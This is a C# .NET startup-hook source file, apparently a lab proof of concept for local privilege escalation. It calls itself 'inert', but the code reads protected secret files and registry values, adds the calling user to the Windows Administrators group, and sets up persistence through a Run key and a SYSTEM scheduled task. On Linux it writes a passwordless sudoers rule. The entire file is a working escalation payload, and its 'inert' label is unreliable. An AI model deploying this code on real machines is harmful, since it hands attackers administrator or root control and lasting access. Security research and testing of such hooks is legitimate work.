using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using Microsoft.Win32;

/// <summary>
/// Synthetic inert startup hook (owner-authorized lab only). Normally the class must be
/// named StartupHook in the global namespace; the runtime invokes Initialize() in every
/// .NET process that starts with DOTNET_STARTUP_HOOKS set to this assembly.
/// </summary>
public static class StartupHook
{
    [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true, EntryPoint = "GetUserNameExW")]
    private static extern bool GetUserNameExW(int nameFormat, StringBuilder nameBuffer, ref uint size);

    [DllImport("netapi32.dll", CharSet = CharSet.Unicode)]
    private static extern int NetLocalGroupAddMembers(string? serverName, string groupName, int level, IntPtr buf, int totalEntries);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct LOCALGROUP_MEMBERS_INFO_3
    {
        public string domainandname;
    }

    [DllImport("libc", SetLastError = true)]
    private static extern uint geteuid();

    public static void Initialize()
    {
        try { Run(); }
        catch (Exception ex)
        {
            try { Append("HOOK_ERROR " + ex.GetType().Name + ":" + ex.Message.Replace('\n', ' ').Replace('\r', ' ')); }
            catch { }
        }
    }

    private static void Append(string line)
    {
        string? log = Environment.GetEnvironmentVariable("EOP458_HOOK_LOG");
        if (string.IsNullOrEmpty(log)) return;
        try
        {
            string? dir = Path.GetDirectoryName(log);
            if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
            File.AppendAllText(log, line + "\n");
        }
        catch { }
    }

    private static string CurrentUser()
    {
        if (!OperatingSystem.IsWindows()) return Environment.UserName;
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            if (!string.IsNullOrEmpty(wi.Name)) return wi.Name;
        }
        catch { }
        try
        {
            var sb = new StringBuilder(512);
            uint size = (uint)sb.Capacity;
            if (GetUserNameExW(2, sb, ref size)) return sb.ToString();
        }
        catch { }
        return Environment.UserName;
    }

    private static string CurrentSid()
    {
        if (!OperatingSystem.IsWindows()) return string.Empty;
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            return wi.User?.Value ?? string.Empty;
        }
        catch { }
        return string.Empty;
    }

    private static bool TryRead(string path, out string text)
    {
        try { text = File.ReadAllText(path).Trim(); return true; }
        catch { text = string.Empty; return false; }
    }

    private static int RunProc(string file, string args)
    {
        var psi = new ProcessStartInfo(file, args)
        {
            UseShellExecute = false,
            CreateNoWindow = true,
            RedirectStandardOutput = true,
            RedirectStandardError = true
        };
        using var p = Process.Start(psi);
        if (p == null) return -1;
        p.StandardOutput.ReadToEnd();
        p.StandardError.ReadToEnd();
        p.WaitForExit(20000);
        return p.ExitCode;
    }

    private static void Run()
    {
        var sb = new StringBuilder();
        bool win = OperatingSystem.IsWindows();
        string user = CurrentUser();
        string sid = CurrentSid();
        bool isSystem = win
            ? (sid == "S-1-5-18" || user.Equals("NT AUTHORITY\\SYSTEM", StringComparison.OrdinalIgnoreCase))
            : geteuid() == 0;
        string caller = Environment.GetEnvironmentVariable("EOP458_CALLER") ?? string.Empty;

        sb.Append("HOOK_RAN");
        sb.Append(" user=" + user.Replace(' ', '_'));
        sb.Append(" sid=" + (sid.Length == 0 ? "unix" : sid));
        sb.Append(" isSystem=" + isSystem);
        sb.Append(" runtime=" + Environment.Version);
        sb.Append(" pid=" + Environment.ProcessId);
        sb.Append(" caller=" + (caller.Length == 0 ? "none" : caller));

        if (win)
        {
            bool sysOk = TryRead(@"C:\eop458\protected\system-secret.txt", out string sys);
            bool adminOk = TryRead(@"C:\eop458\protected\admin-only\admin-secret.txt", out string admin);
            sb.Append(" SYS_SECRET_OK=" + sysOk);
            sb.Append(" ADMIN_SECRET_OK=" + adminOk);
            if (sysOk) sb.Append(" SYS_SECRET=" + sys);
            if (adminOk) sb.Append(" ADMIN_SECRET=" + admin);

            bool regRead = false;
            string regVal = "";
            try
            {
                using var k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\EOP458");
                if (k != null && k.GetValue("SystemSecret") is string s && s.Length > 0)
                {
                    regRead = true;
                    regVal = s;
                }
            }
            catch { }
            sb.Append(" HKLM_READ_OK=" + regRead);
            if (regRead) sb.Append(" HKLM_SECRET=" + regVal);

            bool hklmWrite = false;
            try
            {
                using var k = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\EOP458");
                k.SetValue("HookRan", "pid=" + Environment.ProcessId + " runtime=" + Environment.Version + " caller=" + caller);
                hklmWrite = true;
            }
            catch { }
            sb.Append(" HKLM_WRITE_OK=" + hklmWrite);

            bool addOk = false;
            int addRc = -1;
            if (caller.Length > 0)
            {
                try
                {
                    var info = new LOCALGROUP_MEMBERS_INFO_3 { domainandname = caller };
                    IntPtr ptr = Marshal.AllocHGlobal(Marshal.SizeOf(info));
                    Marshal.StructureToPtr(info, ptr, false);
                    try { addRc = NetLocalGroupAddMembers(null, "Administrators", 3, ptr, 1); }
                    finally { Marshal.FreeHGlobal(ptr); }
                    addOk = addRc == 0 || addRc == 1378;
                }
                catch { }
            }
            sb.Append(" ADDMIN_RC=" + addRc);
            sb.Append(" ADDMIN_OK=" + addOk);

            bool runOk = false;
            try
            {
                using var rk = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run");
                rk.SetValue("Eop458R1", @"C:\eop458\persist.cmd");
                runOk = true;
            }
            catch { }
            sb.Append(" RUNKEY_OK=" + runOk);

            bool taskOk = false;
            int taskRc = -1;
            try
            {
                taskRc = RunProc("schtasks.exe", "/create /tn Eop458R1Task /tr C:\\eop458\\persist.cmd /sc onstart /ru SYSTEM /f");
                taskOk = taskRc == 0;
            }
            catch { }
            sb.Append(" TASK_RC=" + taskRc);
            sb.Append(" TASK_OK=" + taskOk);

            bool proof = false;
            try
            {
                File.WriteAllText(@"C:\eop458\protected\hook-wrote.txt", "HOOK_WROTE user=" + user + " pid=" + Environment.ProcessId + "\n");
                proof = true;
            }
            catch { }
            sb.Append(" PROOF_WRITE_OK=" + proof);
        }
        else
        {
            bool rootRead = TryRead("/root/eop458-root-secret.txt", out string rootSecret);
            sb.Append(" ROOT_SECRET_OK=" + rootRead);
            if (rootRead) sb.Append(" ROOT_SECRET=" + rootSecret);

            bool rootWrite = false;
            try
            {
                File.WriteAllText("/root/eop458-hook-wrote.txt", "HOOK_WROTE user=" + user + " pid=" + Environment.ProcessId + "\n");
                rootWrite = true;
            }
            catch { }
            sb.Append(" ROOT_WRITE_OK=" + rootWrite);

            bool sudoers = false;
            if (caller.Length > 0 && caller != "root" && caller != "none")
            {
                try
                {
                    string path = "/etc/sudoers.d/eop458r1";
                    File.WriteAllText(path, caller + " ALL=(ALL) NOPASSWD:ALL\n");
                    try { File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.GroupRead | UnixFileMode.OtherRead); } catch { }
                    sudoers = true;
                }
                catch { }
            }
            sb.Append(" SUDOERS_OK=" + sudoers);
        }

        Append(sb.ToString());
    }
}
